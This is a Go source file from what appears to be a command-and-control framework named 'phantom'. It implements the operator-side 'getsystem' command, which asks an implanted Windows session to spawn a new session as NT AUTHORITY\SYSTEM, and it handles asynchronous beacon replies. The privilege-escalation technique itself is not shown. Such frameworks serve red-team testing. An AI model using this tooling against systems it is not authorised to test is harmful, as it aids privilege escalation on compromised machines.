package privilege


import (
	"context"

	"google.golang.org/protobuf/proto"

	"github.com/spf13/cobra"

	"github.com/cryptdefender3232/phantom/client/console"
	consts "github.com/cryptdefender3232/phantom/client/constants"
	"github.com/cryptdefender3232/phantom/protobuf/clientpb"
	"github.com/cryptdefender3232/phantom/protobuf/phantompb"
)

func GetSystemCmd(cmd *cobra.Command, con *console.PhantomClient, args []string) {
	session, beacon := con.ActiveTarget.GetInteractive()
	if session == nil && beacon == nil {
		return
	}
	if session == nil {
		con.PrintErrorf("Command is only supported for sessions.\n")
		return
	}
	targetOS := getOS(session, beacon)
	if targetOS != "windows" {
		con.PrintErrorf("Command only supported on Windows.\n")
		return
	}

	process, _ := cmd.Flags().GetString("process")
	config := con.GetActiveSessionConfig()
	if config == nil {
		con.PrintErrorf("Failed to derive active session config.\n")
		return
	}

	if config.HTTPC2ConfigName == "" {
		config.HTTPC2ConfigName = consts.DefaultC2Profile
	}

	ctrl := make(chan bool)
	con.SpinUntil("Attempting to create a new phantom session as 'NT AUTHORITY\\SYSTEM'...", ctrl)

	getSystem, err := con.Rpc.GetSystem(context.Background(), &clientpb.GetSystemReq{
		Request:        con.ActiveTarget.Request(cmd),
		Config:         config,
		HostingProcess: process,
	})
	ctrl <- true
	<-ctrl
	if err != nil {
		con.PrintErrorf("%s\n", err)
		return
	}

	if getSystem.Response != nil && getSystem.Response.Async {
		con.AddBeaconCallback(getSystem.Response.TaskID, func(task *clientpb.BeaconTask) {
			err = proto.Unmarshal(task.Response, getSystem)
			if err != nil {
				con.PrintErrorf("Failed to decode response %s\n", err)
				return
			}
			PrintGetSystem(getSystem, con)
		})
		con.PrintAsyncResponse(getSystem.Response)
	} else {
		PrintGetSystem(getSystem, con)
	}
}

func PrintGetSystem(getsystemResp *phantompb.GetSystem, con *console.PhantomClient) {
	if getsystemResp.Response != nil && getsystemResp.Response.GetErr() != "" {
		con.PrintErrorf("%s\n", getsystemResp.GetResponse().GetErr())
		return
	}
	con.Println()
	con.PrintInfof("A new SYSTEM session should pop soon...\n")
}
